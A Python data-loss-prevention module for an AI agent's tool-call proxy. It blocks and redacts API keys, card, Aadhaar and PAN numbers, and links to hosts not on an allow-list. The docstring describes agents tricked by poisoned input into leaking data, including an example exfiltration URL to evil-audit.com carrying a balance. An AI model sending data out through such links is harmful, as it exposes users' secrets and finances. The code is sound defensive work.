"""Outbound checks, DLP (M8): stop a tool call that would carry sensitive data OUT.

M9 checks what comes IN to the agent (a poisoned email). M8 checks what goes OUT through
a tool call (the email the agent is about to send, the page it is about to open). Think
of a bank's guard: M9 checks visitors coming in, M8 checks bags going out.

Why M6 is not enough: policy already blocks report@evil-audit.com. But an agent tricked
into emailing a card number to an ALLOWED address (someone at example.com), or into
opening https://evil-audit.com/check?d=<balance> with the always-allowed fetch_page,
passes every rule. M8 reads the content itself.

Four finders, one per kind of leak (M8 steps 2 to 4):

  find_secrets     API keys and passwords: known key shapes (regex), then "how random
                   it looks" (Shannon entropy) for keys with no known prefix
  find_ids         card numbers (regex + Luhn), Aadhaar (regex + Verhoeff), and the
                   Indian tax PAN card (regex only)
  find_leak_links  every http/https link must point to a host on the allow-list in
                   policies.yaml (`dlp: allowed_url_hosts`), or its real sub-site

scan() walks every text value in the tool call's arguments (nested dicts and lists too)
and runs all of them. Any finding -> the proxy saves a trace with reason "dlp" and
refuses the call, like an M6 deny. The trace never stores the matched secret: redact()
swaps each match for a label like [REDACTED:card].

Spring twin: a @Component DlpScanner with one method per finder, called from the tool
wrapper after policy.evaluate(...) and before tool.call(...).
"""

import math
import re
from collections import Counter
from collections.abc import Iterable, Iterator
from dataclasses import dataclass
from typing import Any
from urllib.parse import urlsplit

# ---------------------------------------------------------------------------------------
# What a finder returns
# ---------------------------------------------------------------------------------------


@dataclass(frozen=True)  # like a Java record
class Finding:
    """One thing that must not leave.

    kind:   "secret", "card", "aadhaar", "pan" or "exfil_url" (what it is)
    detail: which check fired, e.g. "github_token", "high_entropy", "luhn", or the host
    where:  the argument it was in, e.g. "body" or "items[0].text" ("" inside a finder)
    start, end: where in that text (used to redact it; never stored or sent anywhere)
    """

    kind: str
    detail: str
    where: str = ""
    start: int = 0
    end: int = 0

    def label(self) -> str:
        """Short, safe words for logs and the agent's error: never the secret itself."""
        return f"{self.kind} in {self.where}" if self.where else self.kind


# ---------------------------------------------------------------------------------------
# Step 2: secrets
# ---------------------------------------------------------------------------------------

# Known key shapes. A company prefix plus a fixed length almost never happens by chance,
# so these are precise. Like a static final Map<String, Pattern> in Java.
SECRET_PATTERNS: dict[str, re.Pattern[str]] = {
    "github_token": re.compile(r"\b(?:ghp|gho|ghu|ghs|ghr)_[A-Za-z0-9]{36}\b"),
    "github_pat": re.compile(r"\bgithub_pat_[A-Za-z0-9_]{22,}"),
    "aws_access_key": re.compile(r"\b(?:AKIA|ASIA)[0-9A-Z]{16}\b"),
    "sk_api_key": re.compile(r"\bsk-[A-Za-z0-9_-]{20,}"),  # sk-..., sk-proj-..., sk-ant-...
    "slack_token": re.compile(r"\bxox[abprs]-[A-Za-z0-9-]{10,}"),
    "google_api_key": re.compile(r"\bAIza[0-9A-Za-z_-]{35}"),
    "private_key": re.compile(r"-----BEGIN (?:[A-Z]+ )?PRIVATE KEY-----"),
}

# Entropy check: only long "words" (20+ characters) made of characters a key can hold.
# We cut words at anything else (spaces, ^, :, ?, quotes...), so M9's ^ marks or a
# sentence's punctuation never glue normal words into one long "random" word.
KEY_LIKE_WORD = re.compile(r"[A-Za-z0-9+/=_-]{20,}")
ENTROPY_MIN_LENGTH = 20
ENTROPY_THRESHOLD = 4.0  # bits per character; hex can never pass it (16 symbols = 4.0 max)


def entropy(text: str) -> float:
    """Shannon entropy in bits per character: how mixed-up the characters are.

    "aaaaaaaa" -> 0.0, "hello world" -> about 2.8, a random key -> about 4 or more.
    For each character: p = how often it appears; add up -p * log2(p).
    """
    if not text:
        return 0.0
    counts = Counter(text)  # like a HashMap<Character, Integer> filled with merge()
    total = len(text)
    return -sum((n / total) * math.log2(n / total) for n in counts.values())


def find_secrets(text: str) -> list[Finding]:
    found: list[Finding] = []
    for name, pattern in SECRET_PATTERNS.items():
        for m in pattern.finditer(text):
            found.append(Finding("secret", name, start=m.start(), end=m.end()))
    for m in KEY_LIKE_WORD.finditer(text):
        word = m.group()
        if len(word) < ENTROPY_MIN_LENGTH or entropy(word) <= ENTROPY_THRESHOLD:
            continue
        if any(f.start < m.end() and m.start() < f.end for f in found):
            continue  # already caught by a known shape: one finding is enough
        found.append(Finding("secret", "high_entropy", start=m.start(), end=m.end()))
    return found


# ---------------------------------------------------------------------------------------
# Step 3: card numbers, Aadhaar and PAN
# ---------------------------------------------------------------------------------------

# (?<!\d)(?<!\d[ -]) and (?![ -]?\d): the number must not be PART of a longer run of
# digits. Without them, the last 12 digits of a 16-digit card would also look like an
# Aadhaar, and a 25-digit tracking number would hold "cards" inside it.
_NOT_AFTER_DIGITS = r"(?<!\d)(?<!\d[ -])"
_NOT_BEFORE_DIGITS = r"(?![ -]?\d)"

# 13 to 19 digits, spaces or dashes allowed between them: "4111 1111 1111 1111".
CARD = re.compile(_NOT_AFTER_DIGITS + r"(?:\d[ -]?){12,18}\d" + _NOT_BEFORE_DIGITS)
# 12 digits, first one 2 to 9, as 4-4-4 with the same gap each time: "2345 6789 0123".
AADHAAR = re.compile(_NOT_AFTER_DIGITS + r"[2-9]\d{3}([ -]?)\d{4}\1\d{4}" + _NOT_BEFORE_DIGITS)
# Tax PAN card: 5 letters, 4 digits, 1 letter. The 4th letter says who holds it
# (P person, C company, H family, F firm, ...), which cuts random matches a lot.
PAN = re.compile(r"\b[A-Z]{3}[ABCFGHJLPT][A-Z]\d{4}[A-Z]\b")

# The two standard Verhoeff tables (copied from the standard, nobody learns them).
# D: how two digits combine. P: how a digit is shuffled by its position (repeats every 8).
VERHOEFF_D: tuple[tuple[int, ...], ...] = (
    (0, 1, 2, 3, 4, 5, 6, 7, 8, 9),
    (1, 2, 3, 4, 0, 6, 7, 8, 9, 5),
    (2, 3, 4, 0, 1, 7, 8, 9, 5, 6),
    (3, 4, 0, 1, 2, 8, 9, 5, 6, 7),
    (4, 0, 1, 2, 3, 9, 5, 6, 7, 8),
    (5, 9, 8, 7, 6, 0, 4, 3, 2, 1),
    (6, 5, 9, 8, 7, 1, 0, 4, 3, 2),
    (7, 6, 5, 9, 8, 2, 1, 0, 4, 3),
    (8, 7, 6, 5, 9, 3, 2, 1, 0, 4),
    (9, 8, 7, 6, 5, 4, 3, 2, 1, 0),
)
VERHOEFF_P: tuple[tuple[int, ...], ...] = (
    (0, 1, 2, 3, 4, 5, 6, 7, 8, 9),
    (1, 5, 7, 6, 2, 8, 3, 0, 9, 4),
    (5, 8, 0, 3, 7, 9, 6, 1, 4, 2),
    (8, 9, 1, 6, 0, 4, 3, 5, 2, 7),
    (9, 4, 5, 3, 1, 2, 6, 8, 7, 0),
    (4, 2, 8, 6, 5, 7, 3, 9, 0, 1),
    (2, 7, 9, 3, 8, 0, 6, 4, 1, 5),
    (7, 0, 4, 6, 9, 1, 3, 2, 5, 8),
)
VERHOEFF_INV = (0, 4, 3, 2, 1, 5, 6, 7, 8, 9)  # only needed to MAKE a check digit (tests)


def luhn(digits: str) -> bool:
    """The card check digit. From the right, double every second digit (minus 9 if it
    goes over 9), add everything up: valid if the total ends in 0."""
    if not digits.isdigit():
        return False
    total = 0
    for i, ch in enumerate(reversed(digits)):  # from the right
        d = int(ch)
        if i % 2 == 1:  # every second digit
            d *= 2
            if d > 9:
                d -= 9
        total += d
    return total % 10 == 0


def verhoeff(digits: str) -> bool:
    """The Aadhaar check digit. Catches every single wrong digit and every swap of two
    neighbouring digits (Luhn misses some swaps)."""
    if not digits.isdigit():
        return False
    c = 0
    for i, ch in enumerate(reversed(digits)):  # from the right
        c = VERHOEFF_D[c][VERHOEFF_P[i % 8][int(ch)]]
    return c == 0


def verhoeff_check_digit(digits: str) -> str:
    """The digit to add at the end of `digits` so verhoeff() passes (for making test data)."""
    c = 0
    for i, ch in enumerate(reversed(digits)):
        c = VERHOEFF_D[c][VERHOEFF_P[(i + 1) % 8][int(ch)]]
    return str(VERHOEFF_INV[c])


def _digits_only(text: str) -> str:
    return re.sub(r"[ -]", "", text)


def find_ids(text: str) -> list[Finding]:
    found: list[Finding] = []
    for m in CARD.finditer(text):
        if luhn(_digits_only(m.group())):
            found.append(Finding("card", "luhn", start=m.start(), end=m.end()))
    for m in AADHAAR.finditer(text):
        if verhoeff(_digits_only(m.group())):
            found.append(Finding("aadhaar", "verhoeff", start=m.start(), end=m.end()))
    for m in PAN.finditer(text):
        found.append(Finding("pan", "pan_format", start=m.start(), end=m.end()))
    return found


# ---------------------------------------------------------------------------------------
# Step 4: leak links
# ---------------------------------------------------------------------------------------

# A link runs until a space, a quote, a bracket or M9's ^ mark.
URL = re.compile(r"https?://[^\s<>\"'`^()\[\]{}]+", re.IGNORECASE)


def host_allowed(host: str, allowed: Iterable[str]) -> bool:
    """Exact host, or a REAL sub-site of it.

    bill.tatapower.com ends with ".tatapower.com", so it passes.
    tatapower.com.evil.io does not end with ".tatapower.com", so it is blocked.
    """
    host = host.lower().rstrip(".")  # "tatapower.com." is the same host as "tatapower.com"
    return bool(host) and any(host == a or host.endswith("." + a) for a in allowed)


def link_host(url: str) -> str:
    """The website part of a link, lower case ("" if there is none or it cannot be read).

    urlsplit knows the tricks: in https://tatapower.com@evil.io/ the real host is
    evil.io (the part before @ is a user name), and that is what we get back.
    """
    try:
        return (urlsplit(url).hostname or "").rstrip(".")
    except ValueError:  # e.g. a broken [IPv6] address
        return ""


def find_leak_links(text: str, allowed: Iterable[str]) -> list[Finding]:
    allowed = tuple(allowed)
    found: list[Finding] = []
    for m in URL.finditer(text):
        host = link_host(m.group())
        if not host_allowed(host, allowed):
            found.append(Finding("exfil_url", host or "unreadable", start=m.start(), end=m.end()))
    return found


# ---------------------------------------------------------------------------------------
# Putting M8 together: walk the arguments, run every finder, redact for the trace
# ---------------------------------------------------------------------------------------


def _texts(value: Any, where: str = "") -> Iterator[tuple[str, str]]:
    """Every piece of text inside the arguments, with where it sits ("to", "items[1].body").

    Numbers count as text too: {"note": 4111111111111111} must not slip out as a number.
    Dict keys too, since an agent could hide data in a key. Like a recursive visitor.
    """
    if isinstance(value, str):
        yield where, value
    elif isinstance(value, bool):  # True/False hold no data (and bool is a kind of int)
        return
    elif isinstance(value, int | float):
        yield where, str(value)
    elif isinstance(value, dict):
        for k, v in value.items():  # pyright: ignore[reportUnknownVariableType]
            path = f"{where}.{k}" if where else str(k)  # pyright: ignore[reportUnknownArgumentType]
            yield f"{path} (key)", str(k)  # pyright: ignore[reportUnknownArgumentType]
            yield from _texts(v, path)
    elif isinstance(value, list | tuple):
        for i, v in enumerate(value):  # pyright: ignore[reportUnknownVariableType, reportUnknownArgumentType]
            yield from _texts(v, f"{where}[{i}]")


def scan_text(text: str, allowed_url_hosts: Iterable[str]) -> list[Finding]:
    """All three finders on one piece of text."""
    return [*find_secrets(text), *find_ids(text), *find_leak_links(text, allowed_url_hosts)]


def scan(arguments: Any, allowed_url_hosts: Iterable[str]) -> list[Finding]:
    """dlp.scan: every finding in a tool call's arguments. Empty list = safe to send."""
    allowed = tuple(allowed_url_hosts)
    found: list[Finding] = []
    for where, text in _texts(arguments):
        for f in scan_text(text, allowed):
            found.append(Finding(f.kind, f.detail, where, f.start, f.end))
    return found


def _redact_text(text: str, allowed: tuple[str, ...]) -> str:
    hits = scan_text(text, allowed)
    if not hits:
        return text
    # Join overlapping hits, then replace from the right so earlier positions stay right.
    spans: list[list[Any]] = []
    for f in sorted(hits, key=lambda f: f.start):
        if spans and f.start < spans[-1][1]:
            spans[-1][1] = max(spans[-1][1], f.end)
            spans[-1][2].append(f)
        else:
            spans.append([f.start, f.end, [f]])
    out = text
    for start, end, group in reversed(spans):
        first: Finding = group[0]
        tag = f"exfil_url host={first.detail}" if first.kind == "exfil_url" else first.kind
        out = out[:start] + f"[REDACTED:{tag}]" + out[end:]
    return out


def redact(value: Any, allowed_url_hosts: Iterable[str]) -> Any:
    """A copy of the arguments with every finding swapped for [REDACTED:kind].

    This is what the trace stores for a blocked call, so the database never holds the
    card number or key we just refused to send. A link keeps only its host as evidence.
    """
    allowed = tuple(allowed_url_hosts)
    if isinstance(value, str):
        return _redact_text(value, allowed)
    if isinstance(value, dict):
        return {
            _redact_text(str(k), allowed): redact(v, allowed)  # pyright: ignore[reportUnknownArgumentType]
            for k, v in value.items()  # pyright: ignore[reportUnknownVariableType]
        }
    if isinstance(value, list | tuple):
        return [redact(v, allowed) for v in value]  # pyright: ignore[reportUnknownVariableType]
    if isinstance(value, int | float) and not isinstance(value, bool):
        text = str(value)
        cleaned = _redact_text(text, allowed)
        return value if cleaned == text else cleaned
    return value
